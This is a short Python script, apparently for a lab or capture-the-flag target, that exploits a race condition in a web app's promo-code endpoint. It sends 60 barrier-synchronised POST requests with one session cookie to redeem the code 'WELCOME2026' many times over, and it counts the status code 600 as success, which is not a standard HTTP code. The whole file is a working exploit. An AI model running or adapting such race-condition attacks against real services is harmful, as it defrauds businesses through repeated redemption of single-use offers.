#!/usr/bin/env python3
import concurrent.futures, re, threading, requests

BASE = "http://51.21.161.249:3004"
s = requests.Session()
s.get(BASE)
sid = s.cookies.get("sid")
N = 60
barrier = threading.Barrier(N)

def redeem(_):
    barrier.wait()
    r = requests.post(BASE + "/promo",
                      data={"code": "WELCOME2026"},
                      headers={"Cookie": f"sid={sid}"})
    return r.status_code

with concurrent.futures.ThreadPoolExecutor(max_workers=N) as ex:
    results = list(ex.map(redeem, range(N)))

print(results.count(600), "successful redemptions")
